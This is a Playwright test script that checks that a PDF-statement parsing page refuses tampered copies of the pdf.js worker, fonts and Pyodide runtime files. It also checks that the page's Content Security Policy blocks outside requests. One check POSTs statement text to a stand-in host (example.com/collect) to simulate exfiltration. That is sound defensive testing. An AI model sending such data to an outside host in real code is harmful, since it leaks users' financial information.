// The files exparsed downloads at run time must match a pinned hash, and the page may only send
// requests to the sites it needs. cdn-integrity.js covers the two script tags (pdf.js, SheetJS);
// this covers what is requested by code: the pdf.js worker and standard fonts, and Pyodide's five
// runtime files. Each check serves a changed copy and expects the page to refuse it, then checks
// the genuine worker still reads a PDF and that the Content Security Policy blocks another site.
// Usage: node tests/browser/pinned-downloads.js <page URL>. Exit 1 on failure.
const { chromium } = require("playwright"), path = require("path");
const PDF = path.join(__dirname, "../samples/chase-style.pdf");
const WORKER = "https://cdnjs.cloudflare.com/ajax/libs/pdf.js/3.11.174/pdf.worker.min.js";
const FONT = "https://unpkg.com/pdfjs-dist@3.11.174/standard_fonts/FoxitSerif.pfb";
const PYODIDE = "https://cdn.jsdelivr.net/pyodide/v0.27.2/full/";
const PYODIDE_FILES = ["pyodide.js", "pyodide.asm.js", "pyodide.asm.wasm", "python_stdlib.zip", "pyodide-lock.json"];

// Serves `url` with one byte added; everything else goes to the network unchanged.
const changeOne = (p, url) => p.route(url, async (r) => {
  const genuine = await r.fetch();
  await r.fulfill({ response: genuine, body: Buffer.concat([await genuine.body(), Buffer.from("\n")]) });
});

async function withPage(url, fn) {
  const b = await chromium.launch(), p = await b.newPage();
  try { await p.goto(url); return await fn(p); } finally { await b.close(); }
}

async function readPdf(p) {
  await p.locator("input[type=file]").first().setInputFiles(PDF);
  await p.waitForFunction(() => /integrity check|reconcil|rows?\b/i.test(document.body.innerText), null, { timeout: 60000 }).catch(() => {});
  return /failed its integrity check/.test(await p.locator("body").innerText());
}

(async () => {
  const u = process.argv[2], results = {};

  results.workerRefused = await withPage(u, async (p) => { await changeOne(p, WORKER); return readPdf(p); });

  results.workerFetchedByPage = await withPage(u, async (p) => {
    const req = p.waitForRequest(WORKER, { timeout: 60000 });
    const refused = await readPdf(p);
    return !refused && (await req).resourceType() === "fetch";
  });

  results.fontRefused = await withPage(u, async (p) => {
    await p.route(FONT, (r) => r.fulfill({ status: 200, body: "changed", headers: { "access-control-allow-origin": "*" } }));
    return p.evaluate((f) => fetch(f).then(() => false, () => true), FONT);
  });

  for (const name of PYODIDE_FILES) {
    results["pyodide:" + name] = await withPage(u, async (p) => {
      await changeOne(p, PYODIDE + name);
      await p.locator("input[type=file]").first().setInputFiles(PDF);
      await p.locator("#uwBtn:not([disabled])").waitFor({ timeout: 60000 });
      await p.click("#uwBtn");
      await p.click("#uwRun");
      await p.waitForFunction(() => /integrity check|HEADLINE/.test(document.getElementById("uwStatus").textContent), null, { timeout: 120000 }).catch(() => {});
      return /integrity check/.test(await p.locator("#uwStatus").textContent());
    });
  }

  results.otherSiteBlocked = await withPage(u, (p) => p.evaluate(() => new Promise((resolve) => {
    document.addEventListener("securitypolicyviolation", (e) => resolve(e.effectiveDirective === "connect-src"), { once: true });
    fetch("https://example.com/collect", { method: "POST", body: "statement text" }).catch(() => {});
    setTimeout(() => resolve(false), 5000);
  })));

  const failed = Object.entries(results).filter(([, ok]) => !ok).map(([k]) => k);
  console.log("pinned-downloads:", failed.length ? "FAILED " + failed.join(", ") : "all " + Object.keys(results).length + " checks pass");
  process.exit(failed.length ? 1 : 0);
})();
